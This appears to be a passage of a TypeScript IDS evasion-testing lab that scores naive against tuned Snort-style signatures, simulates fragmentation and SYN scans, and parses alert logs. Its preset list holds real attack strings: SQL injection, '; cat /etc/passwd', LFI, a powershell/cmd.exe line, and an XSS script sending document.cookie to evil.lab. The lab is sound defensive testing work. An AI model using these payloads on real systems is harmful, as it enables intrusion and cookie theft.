        matches.push({
          ...rule.toDict(),
          evidence: `matched ${parts.join(" + ") || "pattern match"}`,
          matched_spans: check.spans,
        });
      }
    }

    return matches;
  }
}

let engineInstance: SignatureEngine | null = null;
let memoryHistory: EvasionTestResult[] | null = null;

export function resetEngineState(): void {
  engineInstance = null;
  memoryHistory = null;
}

export function getEngine(): SignatureEngine {
  if (engineInstance === null) {
    engineInstance = new SignatureEngine();
  }
  return engineInstance;
}

function loadHistoryFromDisk(): EvasionTestResult[] {
  if (memoryHistory !== null) {
    return memoryHistory;
  }
  const logPath = getTestLogPath();
  if (!fs.existsSync(logPath)) {
    memoryHistory = [];
    return memoryHistory;
  }
  try {
    const raw = fs.readFileSync(logPath, "utf-8");
    const parsed = JSON.parse(raw);
    memoryHistory = Array.isArray(parsed) ? (parsed as EvasionTestResult[]) : [];
  } catch {
    memoryHistory = [];
  }
  return memoryHistory;
}

function appendLog(entry: EvasionTestResult, limit: number = 200): void {
  const history = loadHistoryFromDisk();
  history.unshift(entry);
  if (history.length > limit) {
    history.length = limit;
  }
  try {
    fs.mkdirSync(getLogDir(), { recursive: true });
    fs.writeFileSync(getTestLogPath(), JSON.stringify(history, null, 2), "utf-8");
  } catch {
    // keep in-memory history
  }
}

export function getLog(limit: number = 50): EvasionTestResult[] {
  const history = loadHistoryFromDisk();
  return history.slice(0, Math.max(0, limit));
}

export function runEvasionTest(
  payload: string,
  techniqueOrChain: string | string[],
  protocol: string = "http",
  srcKey: string = "lab-client",
  synFlag: boolean = false,
  preprocessorConfig?: Partial<PreprocessorConfig>,
  options?: { recordLog?: boolean; incrementHits?: boolean }
): EvasionTestResult {
  const engine = getEngine();
  const config: PreprocessorConfig = {
    ...DEFAULT_PREPROCESSOR_CONFIG,
    ...(preprocessorConfig ?? {}),
  };
  const pipeline = new PreprocessorPipeline(config);

  const rawList = Array.isArray(techniqueOrChain)
    ? techniqueOrChain
    : [techniqueOrChain];
  const validChain = rawList.filter((t) =>
    Object.prototype.hasOwnProperty.call(EVASION_TECHNIQUES, t)
  );
  const techniques = validChain.length > 0 ? validChain : ["none"];
  const primaryTech = techniques[0];

  const { evaded, steps } = applyEvasionChain(payload, techniques);

  const incHits = options?.incrementHits ?? true;
  const baseline = engine.evaluate(payload, protocol, srcKey, synFlag, false, incHits);
  const after = engine.evaluate(
    evaded,
    protocol,
    `${srcKey}-evaded`,
    synFlag,
    false,
    incHits
  );

  const prep = pipeline.processDetailed(evaded, protocol);
  const normalizedPayload = prep.normalized;
  const actions = [...prep.actions];
  const remediated = engine.evaluate(
    normalizedPayload,
    protocol,
    `${srcKey}-remediated`,
    synFlag,
    config.enablePcreWildcard,
    incHits
  );

  if (
    config.enablePcreWildcard &&
    remediated.length > 0 &&
    (normalizedPayload.includes("?") || normalizedPayload.includes("*"))
  ) {
    const untuned = engine.evaluate(
      normalizedPayload,
      protocol,
      `${srcKey}-check`,
      synFlag,
      false,
      false
    );
    if (untuned.length === 0) {
      actions.push("pcre: matched wildcard/glob obfuscation pattern");
    }
  }

  const baselineBlocked = baseline.length > 0;
  const afterBlocked = after.length > 0;
  const remediatedBlocked = remediated.length > 0;
  const bypassed = baselineBlocked && !afterBlocked;

  let verdict: string;
  if (bypassed && remediatedBlocked) {
    verdict =
      "EVASION BYPASSED NAIVE IDS \u2014 DEFEATED & CAUGHT BY PREPROCESSOR REMEDIATION";
  } else if (bypassed && !remediatedBlocked) {
    verdict = "EVASION SUCCESSFUL \u2014 NAIVE & TUNED SIGNATURES BYPASSED";
  } else if (afterBlocked) {
    verdict = "STILL DETECTED \u2014 EVASION FAILED AGAINST NAIVE SIGNATURE";
  } else {
    verdict = "BENIGN / UNMATCHED \u2014 NO SIGNATURE TRIGGERED ON BASELINE";
  }

  const techniqueMeta =
    techniques.length === 1
      ? EVASION_TECHNIQUES[primaryTech] ?? {}
      : {
          name: `Chain (${techniques.length}): ${techniques
            .map((t) => EVASION_TECHNIQUES[t]?.name ?? t)
            .join(" -> ")}`,
          category: "chain",
          description: "Multi-layer chained evasion sequence.",
          mitre_id: "Multi-Stage",
          remediation_inspector: "multi-pass",
        };

  const result: EvasionTestResult = {
    timestamp: Date.now() / 1000,
    original_payload: payload,
    technique: techniques.join("+"),
    techniques,
    technique_meta: techniqueMeta,
    evasion_chain: steps,
    evaded_payload: evaded,
    normalized_payload: normalizedPayload,
    preprocessor_actions: actions,
    preprocessor_trace: prep.trace,
    preprocessor_passes: prep.passes,
    preprocessor_config: config,
    protocol,
    baseline: { blocked: baselineBlocked, matches: baseline },
    after_evasion: { blocked: afterBlocked, matches: after },
    remediated: { blocked: remediatedBlocked, matches: remediated },
    bypassed_detection: bypassed,
    remediated_detection: remediatedBlocked,
    verdict,
  };

  if (options?.recordLog ?? true) {
    appendLog(result);
  }
  return result;
}

export const PRESET_PAYLOADS: PresetPayload[] = [
  {
    id: "sqli-union",
    label: "SQLi \u2014 UNION SELECT dump",
    protocol: "http",
    attack_class: "SQL Injection",
    payload: "' UNION SELECT username, password FROM users-- -",
  },
  {
    id: "sqli-tautology",
    label: "SQLi \u2014 OR 1=1 tautology",
    protocol: "http",
    attack_class: "SQL Injection",
    payload: "admin' OR 1=1--",
  },
  {
    id: "xss-script",
    label: "XSS \u2014 script tag injection",
    protocol: "http",
    attack_class: "Cross-Site Scripting",
    payload:
      "<script>document.location='http://evil.lab/c?'+document.cookie</script>",
  },
  {
    id: "cmdi-cat",
    label: "Command Injection \u2014 cat /etc/passwd",
    protocol: "tcp",
    attack_class: "Command Injection",
    payload: "; cat /etc/passwd",
  },
  {
    id: "lfi-passwd",
    label: "LFI \u2014 /etc/passwd access",
    protocol: "http",
    attack_class: "Local File Inclusion",
    payload: "GET /etc/passwd HTTP/1.1",
  },
  {
    id: "rce-cmd",
    label: "Remote Shell \u2014 cmd.exe",
    protocol: "tcp",
    attack_class: "Remote Code Execution",
    payload: "powershell -enc ... & cmd.exe /c whoami",
  },
  {
    id: "icmp-oversized",
    label: "ICMP oversized payload (80 bytes)",
    protocol: "icmp",
    attack_class: "Covert Tunneling",
    payload: "A".repeat(80),
  },
];

export const BENIGN_CORPUS: BenignSample[] = [
  {
    id: "benign-home",
    label: "Standard HTTP GET index",
    protocol: "http",
    payload: "GET /index.html?id=42&page=overview HTTP/1.1",
  },
  {
    id: "benign-api",
    label: "JSON API product search",
    protocol: "http",
    payload: "GET /api/v2/catalog?category=networking&sort=price_asc HTTP/1.1",
  },
  {
    id: "benign-article",
    label: "Blog post mentioning SQL concepts",
    protocol: "http",
    payload: "POST /notes body=We reviewed database joins and table indexes today.",
  },
  {
    id: "benign-ssh",
    label: "Normal TCP health check",
    protocol: "tcp",
    payload: "PING healthcheck-node-04 OK 200",
  },
  {
    id: "benign-ping",
    label: "Standard 56-byte ICMP echo",
    protocol: "icmp",
    payload: "0123456789abcdef0123456789abcdef0123456789abcdef01234567",
  },
];

export interface MatrixCell {
  preset_id: string;
  technique: string;
  baseline_blocked: boolean;
  naive_blocked: boolean;
  tuned_blocked: boolean;
  status: "remediated" | "bypassed" | "detected" | "benign";
  actions_count: number;
  evaded_preview: string;
  normalized_preview: string;
  recommended_fix: string | null;
}

export interface MatrixReport {
  presets: PresetPayload[];
  techniques: Array<{ key: string; meta: EvasionTechniqueMeta }>;
  cells: MatrixCell[];
  summary: {
    total_tests: number;
    naive_bypasses: number;
    naive_bypass_rate: number;
    tuned_detections: number;
    tuned_remediation_rate: number;
    blind_spots: number;
    benign_total: number;
    false_positives: number;
    false_positive_rate: number;
  };
  false_positive_details: Array<{
    sample: BenignSample;
    matches: RuleMatch[];
  }>;
  preprocessor_config: PreprocessorConfig;
}

export function runCoverageMatrix(
  preprocessorConfig?: Partial<PreprocessorConfig>
): MatrixReport {
  const config: PreprocessorConfig = {
    ...DEFAULT_PREPROCESSOR_CONFIG,
    ...(preprocessorConfig ?? {}),
  };
  const techKeys = Object.keys(EVASION_TECHNIQUES).filter((k) => k !== "none");
  const cells: MatrixCell[] = [];

  let naiveBypasses = 0;
  let tunedDetections = 0;
  let blindSpots = 0;

  for (const preset of PRESET_PAYLOADS) {
    for (const tech of techKeys) {
      const res = runEvasionTest(
        preset.payload,
        tech,
        preset.protocol,
        `matrix-${preset.id}-${tech}`,
        false,
        config,
        { recordLog: false, incrementHits: false }
      );

      let status: MatrixCell["status"] = "benign";
      let recommendedFix: string | null = null;
      if (res.bypassed_detection && res.remediated_detection) {
        status = "remediated";
        naiveBypasses += 1;
        tunedDetections += 1;
      } else if (res.bypassed_detection && !res.remediated_detection) {
        status = "bypassed";
        naiveBypasses += 1;
        blindSpots += 1;
        const inspector = EVASION_TECHNIQUES[tech].remediation_inspector;
        recommendedFix = `Enable ${inspector} inspector to normalize ${EVASION_TECHNIQUES[tech].name}`;
      } else if (res.after_evasion.blocked) {
        status = "detected";
        if (res.remediated_detection) tunedDetections += 1;
      }

      cells.push({
        preset_id: preset.id,
        technique: tech,
        baseline_blocked: res.baseline.blocked,
        naive_blocked: res.after_evasion.blocked,
        tuned_blocked: res.remediated.blocked,
        status,
        actions_count: res.preprocessor_actions.length,
        evaded_preview: res.evaded_payload.slice(0, 72),
        normalized_preview: res.normalized_payload.slice(0, 72),
        recommended_fix: recommendedFix,
      });
    }
  }

  // Evaluate False Positive Rate on Benign Corpus
  const engine = getEngine();
  const pipeline = new PreprocessorPipeline(config);
  const fpDetails: Array<{ sample: BenignSample; matches: RuleMatch[] }> = [];
  for (const sample of BENIGN_CORPUS) {
    const [norm] = pipeline.process(sample.payload, sample.protocol);
    const matches = engine.evaluate(
      norm,
      sample.protocol,
      `benign-${sample.id}`,
      false,
      config.enablePcreWildcard,
      false
    );
    if (matches.length > 0) {
      fpDetails.push({ sample, matches });
    }
  }

  const totalTests = cells.length;
  return {
    presets: PRESET_PAYLOADS,
    techniques: techKeys.map((key) => ({ key, meta: EVASION_TECHNIQUES[key] })),
    cells,
    summary: {
      total_tests: totalTests,
      naive_bypasses: naiveBypasses,
      naive_bypass_rate:
        totalTests > 0 ? Number(((naiveBypasses / totalTests) * 100).toFixed(1)) : 0,
      tuned_detections: tunedDetections,
      tuned_remediation_rate:
        totalTests > 0 ? Number(((tunedDetections / totalTests) * 100).toFixed(1)) : 0,
      blind_spots: blindSpots,
      benign_total: BENIGN_CORPUS.length,
      false_positives: fpDetails.length,
      false_positive_rate: Number(
        ((fpDetails.length / BENIGN_CORPUS.length) * 100).toFixed(1)
      ),
    },
    false_positive_details: fpDetails,
    preprocessor_config: config,
  };
}

export interface FragmentPacket {
  id: number;
  offset: number;
  length: number;
  more_fragments: boolean;
  wire_order: number;
  data: string;
  hex: string;
  naive_matched: boolean;
}

export interface FragmentSimulationResult {
  payload: string;
  protocol: string;
  mtu_bytes: number;
  out_of_order: boolean;
  fragments: FragmentPacket[];
  naive_any_matched: boolean;
  reassembled_payload: string;
  tuned_matches: RuleMatch[];
}

export function simulateFragmentation(
  payload: string,
  protocol: string = "http",
  mtuBytes: number = 8,
  outOfOrder: boolean = true
): FragmentSimulationResult {
  const safeMtu = Math.max(4, Math.min(64, Math.floor(mtuBytes)));
  const engine = getEngine();
  const rawChunks: Array<{ id: number; offset: number; data: string }> = [];
  let id = 1;
  for (let offset = 0; offset < payload.length; offset += safeMtu) {
    rawChunks.push({
      id: id++,
      offset,
      data: payload.slice(offset, offset + safeMtu),
    });
  }

  const wireIndices = rawChunks.map((_, idx) => idx);
  if (outOfOrder && wireIndices.length > 2) {
    // Deterministic out-of-order permutation (swap pairs)
    for (let i = 0; i < wireIndices.length - 1; i += 2) {
      const tmp = wireIndices[i];
      wireIndices[i] = wireIndices[i + 1];
      wireIndices[i + 1] = tmp;
    }
  }

  const fragments: FragmentPacket[] = wireIndices.map((origIdx, wireIdx) => {
    const chunk = rawChunks[origIdx];
    const naiveMatches = engine.evaluate(
      chunk.data,
      protocol,
      `frag-${chunk.id}`,
      false,
      false,
      false
    );
    const hex = Buffer.from(chunk.data, "utf-8")
      .toString("hex")
      .match(/.{1,2}/g)
      ?.join(" ") ?? "";
    return {
      id: chunk.id,
      offset: chunk.offset,
      length: Buffer.byteLength(chunk.data, "utf-8"),
      more_fragments: origIdx < rawChunks.length - 1,
      wire_order: wireIdx + 1,
      data: chunk.data,
      hex,
      naive_matched: naiveMatches.length > 0,
    };
  });

  // Stream reassembly sorts by offset
  const reassembled = [...fragments]
    .sort((a, b) => a.offset - b.offset)
    .map((f) => f.data)
    .join("");
  const tunedMatches = engine.evaluate(
    reassembled,
    protocol,
    "frag-reassembled",
    false,
    true,
    false
  );

  return {
    payload,
    protocol,
    mtu_bytes: safeMtu,
    out_of_order: outOfOrder,
    fragments,
    naive_any_matched: fragments.some((f) => f.naive_matched),
    reassembled_payload: reassembled,
    tuned_matches: tunedMatches,
  };
}

export interface SynScanEvent {
  seq: number;
  time_sec: number;
  dst_port: number;
  naive_alert: boolean;
  window_count: number;
  tuned_alert: boolean;
}

export interface SynScanSimulationResult {
  packet_count: number;
  interval_ms: number;
  threshold_count: number;
  threshold_window_sec: number;
  profile: string;
  naive_alert_count: number;
  tuned_alert_count: number;
  events: SynScanEvent[];
  summary: string;
}

export function simulateSynScan(
  packetCount: number = 12,
  intervalMs: number = 250,
  thresholdCount: number = 5,
  thresholdWindowSec: number = 10
): SynScanSimulationResult {
  const safeCount = Math.max(1, Math.min(40, Math.floor(packetCount)));
  const safeInterval = Math.max(50, Math.min(15000, Math.floor(intervalMs)));
  const safeThresh = Math.max(2, Math.min(30, Math.floor(thresholdCount)));
  const safeWindow = Math.max(1, Math.min(60, Math.floor(thresholdWindowSec)));

  const commonPorts = [
    21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 3306, 3389, 5432, 6379,
    8080, 8443, 9200, 27017, 5000,
  ];

  const timestamps: number[] = [];
  const events: SynScanEvent[] = [];
  let naiveAlerts = 0;
  let tunedAlerts = 0;

  for (let i = 0; i < safeCount; i++) {
    const tSec = Number(((i * safeInterval) / 1000).toFixed(2));
    timestamps.push(tSec);
    const windowCount = timestamps.filter((t) => tSec - t <= safeWindow).length;
    const naiveAlert = true; // Naive rule alerts on every single SYN flag
    const tunedAlert = windowCount >= safeThresh;
    if (naiveAlert) naiveAlerts += 1;
    if (tunedAlert) tunedAlerts += 1;

    events.push({
      seq: i + 1,
      time_sec: tSec,
      dst_port: commonPorts[i % commonPorts.length] + Math.floor(i / commonPorts.length) * 100,
      naive_alert: naiveAlert,
      window_count: windowCount,
      tuned_alert: tunedAlert,
    });
  }

  const profile =
    safeInterval <= 500
      ? "Aggressive Scan (nmap -T4)"
      : safeInterval <= 2500
        ? "Normal Scan (nmap -T3)"
        : "Stealth / Low-and-Slow (nmap -T1)";

  const summary =
    tunedAlerts > 0
      ? `Tuned detection_filter suppressed ${naiveAlerts - tunedAlerts} noisy initial packets and fired ${tunedAlerts} high-confidence port-scan alerts once rate hit ${safeThresh} SYNs/${safeWindow}s.`
      : `Low-and-slow evasion succeeded against ${safeThresh}/${safeWindow}s filter (peak ${Math.max(...events.map((e) => e.window_count))} SYNs in window) while naive rule fired ${naiveAlerts} false-positive alerts.`;

  return {
    packet_count: safeCount,
    interval_ms: safeInterval,
    threshold_count: safeThresh,
    threshold_window_sec: safeWindow,
    profile,
    naive_alert_count: naiveAlerts,
    tuned_alert_count: tunedAlerts,
    events,
    summary,
  };
}

export interface SnortAlertRecord {
  timestamp: string;
  gid: number | null;
  sid: number | null;
  rev: number | null;
  msg: string;
  classification: string | null;
  priority: number | null;
  protocol: string | null;
  src: string | null;
  dst: string | null;
  raw: string;
}

export interface SnortAlertsResponse {
  exists: boolean;
  source_file: string | null;
  updated_at: string | null;
  total_parsed: number;
  alerts: SnortAlertRecord[];
}

const SNORT_ALERT_FILENAMES = ["alert_fast.txt", "fast.log", "alert_fast"] as const;
const MAX_ALERT_READ_BYTES = 256 * 1024;

export function parseSnortFastLine(line: string): SnortAlertRecord | null {
  const raw = line.trim();
  if (!raw) return null;

  // Standard Snort 2 / Snort 3 alert_fast format:
  // 04/15-14:22:10.123456 [**] [1:1000013:3] "Msg" [**] [Classification: ...] [Priority: 1] {TCP} src -> dst
  const mainMatch = raw.match(
    /^(\S+)\s+\[\*\*\]\s+\[(\d+):(\d+):(\d+)\]\s+(?:"([^"]+)"|(.+?))\s+\[\*\*\]\s*(.*)$/
  );
  if (!mainMatch) {
    return {
      timestamp: "",
      gid: null,
      sid: null,
      rev: null,
      msg: raw,
      classification: null,
      priority: null,
      protocol: null,
      src: null,
      dst: null,
      raw,
    };
  }

  const timestamp = mainMatch[1];
  const gid = Number.parseInt(mainMatch[2], 10);
  const sid = Number.parseInt(mainMatch[3], 10);
  const rev = Number.parseInt(mainMatch[4], 10);
  const msg = (mainMatch[5] ?? mainMatch[6] ?? "").trim();
  const tail = mainMatch[7] ?? "";

  const classMatch = tail.match(/\[Classification:\s*([^\]]+)\]/i);
  const prioMatch = tail.match(/\[Priority:\s*(\d+)\]/i);
  const protoMatch = tail.match(/\{([^}]+)\}\s*(\S+)\s*->\s*(\S+)/);

  return {
    timestamp,
    gid: Number.isFinite(gid) ? gid : null,
    sid: Number.isFinite(sid) ? sid : null,
    rev: Number.isFinite(rev) ? rev : null,
    msg,
    classification: classMatch ? classMatch[1].trim() : null,
    priority: prioMatch ? Number.parseInt(prioMatch[1], 10) : null,
    protocol: protoMatch ? protoMatch[1].trim() : null,
    src: protoMatch ? protoMatch[2].trim() : null,
    dst: protoMatch ? protoMatch[3].trim() : null,
    raw,
  };
}

export function readSnortAlerts(limit: number = 100): SnortAlertsResponse {
  const safeLimit = Math.max(1, Math.min(500, Math.floor(limit || 100)));
  const baseDir = path.resolve(getLogDir());

  let chosenPath: string | null = null;
  let chosenName: string | null = null;
  let chosenStat: fs.Stats | null = null;

  for (const fileName of SNORT_ALERT_FILENAMES) {
    const candidate = path.resolve(baseDir, fileName);
    if (!candidate.startsWith(baseDir + path.sep)) {
      continue;
    }
    try {
      const stat = fs.statSync(candidate);
      if (stat.isFile()) {
        if (!chosenStat || stat.mtimeMs > chosenStat.mtimeMs) {
          chosenPath = candidate;
          chosenName = fileName;
          chosenStat = stat;
        }
      }
    } catch {
      // candidate does not exist
    }
  }

  if (!chosenPath || !chosenName || !chosenStat) {
    return {
      exists: false,
      source_file: null,
      updated_at: null,
      total_parsed: 0,
      alerts: [],
    };
  }

  let text = "";
  try {
    const fileSize = chosenStat.size;
    const readLength = Math.min(fileSize, MAX_ALERT_READ_BYTES);
    const startOffset = Math.max(0, fileSize - readLength);
    const buf = Buffer.alloc(readLength);
    const fd = fs.openSync(chosenPath, "r");
    try {
      fs.readSync(fd, buf, 0, readLength, startOffset);
    } finally {
      fs.closeSync(fd);
    }
    text = buf.toString("utf-8");
    if (startOffset > 0) {
      // Drop partial leading line if we started reading mid-file
      const firstNl = text.indexOf("\n");
      text = firstNl >= 0 ? text.slice(firstNl + 1) : "";
    }
  } catch {
    return {
      exists: false,
      source_file: chosenName,
      updated_at: chosenStat.mtime.toISOString(),
      total_parsed: 0,
      alerts: [],
    };
  }

  const parsed = text
    .split(/\r?\n/)
    .map((line) => parseSnortFastLine(line))
    .filter((rec): rec is SnortAlertRecord => rec !== null);

  const newestFirst = parsed.reverse();
  return {
    exists: true,
    source_file: chosenName,
    updated_at: chosenStat.mtime.toISOString(),
    total_parsed: newestFirst.length,
    alerts: newestFirst.slice(0, safeLimit),
  };
}

